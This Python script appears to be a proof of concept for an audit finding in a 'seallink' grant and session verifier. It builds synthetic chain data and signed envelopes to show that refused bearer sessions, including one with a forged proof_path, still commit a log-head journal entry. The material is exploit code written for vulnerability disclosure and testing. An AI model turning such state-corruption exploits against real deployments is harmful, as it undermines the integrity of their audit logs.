#!/usr/bin/env python3
"""PoC for S5-NEW2 [Class I — HIGH, NEW White-Box Code Exploit]:
`verify_bearer_session` (`tools/seallink_verifier.py` L22649) passes the RAW `FencedJournal`
(ZERO `ReadOnlyJournalOverlay`!) directly into `_validate_session_backing_grant`, which executes
`verify_notary_act(..., journal=journal, log_ctx=notary_log_ctx)` at L22358 BEFORE:
  - `proof_path` live-anchor verification (L22426),
  - `root_env` signature verification (L22523),
  - `executor_cfg` check (L22683 / L22759),
  - `action` / `where` / `disclosed_clauses` / `QUOTA_EXCEEDED` checks (L22686-23103)!
Result:
  (1) A bearer session with a FORGED/REORGED `proof_path` + valid `notary_log_ctx` permanently
      commits `log-head` to `FencedJournal` & advances `external_witness["pos"]` (+1) BEFORE
      returning `REFUSE SESSION_INVALID` (`journal_writes=[]`);
  (2) A valid bearer session calling a REFUSED constraint (`INVOKE_CONSTRAINT_FAILED`) permanently
      commits `log-head` & advances `external_witness["pos"]` (+1) with `journal_writes=[]`!
Negative control: `verify_bearer_session` refusing BEFORE `_validate_session_backing_grant`
(invalid/unknown bearer token -> `SESSION_INVALID`) leaves `journal.pos` & `ew.pos` unchanged.
"""
from __future__ import annotations

import copy
import sys
import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def kp(seed: str) -> dict:
    sk = sl.deterministic_privkey(f"poc-s5new2:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5new2-h:{lbl}".encode()).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def main() -> int:
    tip_h, now = 750000, 1770000000
    tip_t = now - 60
    tip_mtp = tip_t - 300
    fk, ao, ag, ex, dv, dl, cs, rk, no, ng, nr = (
        kp(s) for s in ("f", "ao", "ag", "ex", "dv", "dl", "cs", "rk", "no", "ng", "nr")
    )
    ftx = h32("ftx")
    ch = {
        "best_header_height": tip_h,
        "blocks": {bh(h): h for h in range(tip_h - 3000, tip_h + 1)},
        "block_times": {str(h): tip_mtp - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)},
        "clock_watermark": now - 100,
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "credible_utc_interval": [now - 10, now + 10],
        "genesis": GENESIS, "in_ibd": False, "names": {}, "network": "main", "node_reachable": True,
        "now": now,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": bh(tip_h)}, "end": {"height": tip_h, "hash": bh(tip_h)}},
        "tip_first_sight": tip_t, "tip_hash": bh(tip_h), "tip_header_time": tip_t, "tip_height": tip_h,
        "tip_median_time_past": tip_mtp, "txindex": True,
        "txs": {ftx: {"block_hash": bh(tip_h - 2999), "block_time": tip_mtp - 2999 * 600, "confirmed_height": tip_h - 2999, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
    }

    def w_in(ptx=ftx, pv=0, ki=fk):
        return sv.make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(txid, h, outs, inputs=None, opr=None):
        o = copy.deepcopy(outs)
        if opr is not None and "0" not in o:
            o["0"] = {"script_pubkey_hex": opr, "value_sat": 0}
        ch["txs"][txid] = {"block_hash": bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h, "inputs": inputs or [w_in()], "outputs": o}

    def add_name(name, reg, ok, gk, extra=None):
        val = {"link": {"grant": gk["xonly"]}}
        if extra:
            val["link"].update(extra)
        rec = sv.make_name_history(name, reg, ok["owner_pol"], val, first_height=748000, update_height=749000)
        for u in rec["updates"]:
            if u.get("confirmed_height") is not None:
                u["block_hash"] = bh(u["confirmed_height"])
                u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
        ch["names"][name] = rec

    areg, nreg = {"txid": h32("areg"), "vout": 0}, {"txid": h32("nreg"), "vout": 0}
    apin = {"name": "d/alice", "registration": areg, "owner_policy": ao["owner_pol"]}
    npin = {"name": "d/notary", "registration": nreg, "owner_policy": no["owner_pol"]}
    add_name("d/alice", areg, ao, ag)
    add_name("d/notary", nreg, no, ng, {"notary": nr["xonly"]})

    rtx = h32("row-tx")
    add_tx(rtx, 749350, {"0": {"script_pubkey_hex": rk["p2wpkh_spk"], "value_sat": 1000}})
    rstx, rlk = h32("rseal"), kp("rlk")
    add_tx(rstx, 749400, {"0": {"script_pubkey_hex": ao["p2wpkh_spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": rlk["p2wpkh_spk"], "value_sat": 1000}})
    qm = [{"kind": "seallink/count", "resource": "mailbox:d/alice:primary", "unit": "messages", "window": "seconds:3600", "max": "1"}]
    caps = [{"action": "mail/send", "target": "mailbox:d/alice:primary", "where": {"to": {"in": ["bob@example.com"]}}, "quotas": qm}]
    rgp = {
        "type": "seallink-grant/1", "network": "main", "genesis": GENESIS,
        "issuer": {**apin, "role_policy": {"m": 1, "pks": [ag["xonly"]]}},
        "executor": {"name": "d/alice", "key": ex["xonly"]}, "recipient": {"mode": "key", "key": dv["xonly"]},
        "capabilities": caps,
        "delegate": {
            "key": dl["xonly"], "child_seal_key": cs["pk33"], "notaries": [npin], "pools": qm,
            "groups": [{
                "ranges": [{"txid": rtx, "first": 0, "count": 1, "script_policy": rk["owner_pol"]}],
                "template": {"executor": {"name": "d/alice", "key": ex["xonly"]}, "recipient_rule": {"mode": "exact_key", "key": dv["xonly"]}, "capabilities": caps, "notary_mode": "required_act", "notary_name": "d/notary"},
            }],
        },
        "revocation": {"mode": "seal", "kind": "revocable", "construction": "W", "seal": {"txid": rstx, "vout": 0, "script_policy": ao["owner_pol"]}},
        "recent_block": bh(749500), "not_before_height": 749500, "not_after_height": 760000, "min_depth": 1,
    }
    rg = sl.sign_envelope(rgp, [ag["sk"]])
    rgid = sl.object_id(rgp)
    ritx = h32("ritx")
    add_tx(ritx, 749600, {}, inputs=[w_in(rstx, 1, rlk)], opr=sl.encode_opreturn(0x01, sl.signing_digest({"genesis": GENESIS, "grant_content_addr": sl.content_addr(rg), "grant_id": rgid, "type": "seallink-issuance/1"}).hex()).hex())

    cstx, clk = h32("cseal"), kp("clk")
    add_tx(cstx, 749550, {"0": {"script_pubkey_hex": cs["p2wpkh_spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": clk["p2wpkh_spk"], "value_sat": 1000}})
    cgp = {
        "type": "seallink-grant/1", "network": "main", "genesis": GENESIS,
        "parent": {"grant_id": rgid, "ordinal": 1},
        "executor": {"name": "d/alice", "key": ex["xonly"]}, "recipient": {"mode": "key", "key": dv["xonly"]},
        "capabilities": caps,
        "revocation": {"mode": "seal", "kind": "revocable", "construction": "W", "seal": {"txid": cstx, "vout": 0, "script_policy": cs["owner_pol"]}},
        "recent_block": bh(749550), "not_before_height": 749550, "not_after_height": 760000, "min_depth": 1,
    }
    cg = sl.sign_envelope(cgp, [dl["sk"]])
    cgid = sl.object_id(cgp)
    citx = h32("citx")
    add_tx(citx, 749650, {}, inputs=[w_in(cstx, 1, clk), w_in(rtx, 0, rk)], opr=sl.encode_opreturn(0x01, sl.signing_digest({"genesis": GENESIS, "grant_content_addr": sl.content_addr(cg), "grant_id": cgid, "type": "seallink-issuance/1"}).hex()).hex())

    gseal_tx = h32("gseal")
    add_tx(gseal_tx, 749500, {"0": {"script_pubkey_hex": no["p2wpkh_spk"], "value_sat": 10000}})
    gseal_op = {"txid": gseal_tx, "vout": 0}
    lid = sl.compute_log_id("main", GENESIS, "notary", "d/notary", nreg, gseal_op)
    na_p = {
        "type": "seallink-notary/1", "network": "main", "genesis": GENESIS,
        "notary": {**npin, "role_policy": {"m": 1, "pks": [nr["xonly"]]}},
        "act_kind": "child-within-parent", "target_sha256": cgid,
        "details": {"kind": "child-within-parent", "parent_grant_id": rgid, "child_grant_id": cgid, "ordinal": 1},
        "lifecycle": "log_tracked", "log_id": lid,
        "tip_height": 749700, "tip_hash": bh(749700), "attested_at": now - 1000,
    }
    na_env = sl.sign_envelope(na_p, [nr["sk"]])
    na_leaf = sl.log_entry_digest(0x01, sl.content_addr(na_env))
    broot, bproofs = sl.build_log_batch_root([na_leaf])
    cp1_p = {
        "type": "seallink-log-checkpoint/1", "network": "main", "genesis": GENESIS,
        "log_id": lid, "role": "notary", "issuer": {**npin, "role_policy": {"m": 1, "pks": [nr["xonly"]]}},
        "seq": 1, "genesis_seal_outpoint": gseal_op, "prev_log_outpoint": gseal_op,
        "next_log_vout": 1, "next_log_policy": no["owner_pol"],
        "batch_root": broot, "batch_count": 1, "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT, "terminal": False,
    }
    cp1 = sl.sign_envelope(cp1_p, [nr["sk"]])
    cp1_tx = h32("cp1-tx")
    add_tx(cp1_tx, 749750, {
        "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(), "value_sat": 0},
        "1": {"script_pubkey_hex": no["p2wpkh_spk"], "value_sat": 10000},
    }, inputs=[w_in(gseal_tx, 0, no)])
    ch["txs"][gseal_tx]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    log_ctx = {"batch_proof": bproofs[na_leaf], "checkpoint": cp1, "checkpoint_txid": cp1_tx, "head_checkpoint": cp1, "head_checkpoint_txid": cp1_tx, "smt_proof": sl.smt_prove({}, f"act:{sl.object_id(na_p)}|*")}

    ecfg = {"name": "d/alice", "key": ex["xonly"], "self_hosted": True, "pin": apin}
    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enabled_modules=sv.ALL_OPTIONAL_MODULES)
    body = b"hi"

    def mk_sess_j(lbl, pp_seed):
        jid, sid, tok = h32(lbl), h32(f"sid-{lbl}"), h32(f"tok-{lbl}")
        ew = {"journal_id": jid, "network": "main", "genesis": GENESIS, "pos": 0, "commitment": None, "active_write_token": 1}
        j = sv.FencedJournal(journal_id=jid, chain_scope=("main", GENESIS), write_token=1, external_witness=ew, enabled_modules=sv.ALL_OPTIONAL_MODULES)
        ew["commitment"] = j.commitment
        j.append("session-state", {
            "expires_at": now + 900, "grant_id": cgid, "nonce": h32(f"sn-{lbl}"), "op": "open",
            "proof_path": pp_seed, "quotas": qm, "recorded_at": now - 100, "request_id": sid,
            "root_recent_height": 749500, "session_id": sid, "slot_binding": "slot-1",
            "token_sha256": sl.sha256(tok.encode()).hex(),
        })
        return j, ew, tok

    # POSITIVE 1: Corrupted/forged proof_path + valid notary_log_ctx -> writes log-head BEFORE failing proof_path!
    j1, ew1, tok1 = mk_sess_j("j1", [{"grant_id": rgid, "issuance_txid": h32("forged-itx")}, {"grant_id": cgid, "issuance_txid": citx}])
    pos0 = j1.pos
    r1 = v.verify_bearer_session(
        tok1, "slot-1", sv.ChainView(ch), j1,
        grant_env=cg, parent_grant_env=rg, action="mail/send", target="mailbox:d/alice:primary",
        arguments={"to": "bob@example.com", "subject": "hi", "body_sha256": sl.sha256(body).hex(), "size_bytes": str(len(body))},
        raw_body_bytes=body, executor_cfg=ecfg, notary_act=na_env, notary_log_ctx=log_ctx,
    )
    assert r1.verdict == "REFUSE" and r1.refusal_code == "SESSION_INVALID" and r1.journal_writes == []
    assert j1.pos == pos0 + 1 and ew1["pos"] == pos0 + 1 and j1.entries[-1]["kind"] == "log-head"
    print(f"PASS [positive 1 — forged proof_path]: returned {r1.verdict} {r1.refusal_code} (journal_writes=0) YET committed log-head (pos {pos0} -> {j1.pos}, ew.pos={ew1['pos']})")

    # POSITIVE 2: Valid bearer session failing `where` (INVOKE_CONSTRAINT_FAILED) commits log-head!
    j2, ew2, tok2 = mk_sess_j("j2", [{"grant_id": rgid, "issuance_txid": ritx}, {"grant_id": cgid, "issuance_txid": citx}])
    pos2 = j2.pos
    r2 = v.verify_bearer_session(
        tok2, "slot-1", sv.ChainView(ch), j2,
        grant_env=cg, parent_grant_env=rg, action="mail/send", target="mailbox:d/alice:primary",
        arguments={"to": "eve@evil.com", "subject": "hi", "body_sha256": sl.sha256(body).hex(), "size_bytes": str(len(body))},
        raw_body_bytes=body, executor_cfg=ecfg, notary_act=na_env, notary_log_ctx=log_ctx,
    )
    assert r2.verdict == "REFUSE" and r2.refusal_code == "INVOKE_CONSTRAINT_FAILED" and r2.journal_writes == []
    assert j2.pos == pos2 + 1 and ew2["pos"] == pos2 + 1 and j2.entries[-1]["kind"] == "log-head"
    print(f"PASS [positive 2 — refused where]: returned {r2.verdict} {r2.refusal_code} (journal_writes=0) YET committed log-head (pos {pos2} -> {j2.pos}, ew.pos={ew2['pos']})")

    # NEGATIVE CONTROL: Unknown bearer token refuses BEFORE _validate_session_backing_grant -> 0 mutations!
    j_neg, ew_neg, _ = mk_sess_j("j-neg", [{"grant_id": rgid, "issuance_txid": ritx}, {"grant_id": cgid, "issuance_txid": citx}])
    pos_n = j_neg.pos
    r_neg = v.verify_bearer_session(
        h32("unknown-token"), "slot-1", sv.ChainView(ch), j_neg,
        grant_env=cg, parent_grant_env=rg, action="mail/send", target="mailbox:d/alice:primary",
        arguments={"to": "bob@example.com", "subject": "hi", "body_sha256": sl.sha256(body).hex(), "size_bytes": str(len(body))},
        raw_body_bytes=body, executor_cfg=ecfg, notary_act=na_env, notary_log_ctx=log_ctx,
    )
    assert r_neg.verdict == "REFUSE" and r_neg.refusal_code == "SESSION_INVALID" and j_neg.pos == pos_n and ew_neg["pos"] == pos_n
    print(f"PASS [negative control]: unknown bearer token refused ({r_neg.refusal_code}) with 0 journal mutations (pos={j_neg.pos})")
    return 0


if __name__ == "__main__":
    sys.exit(main())
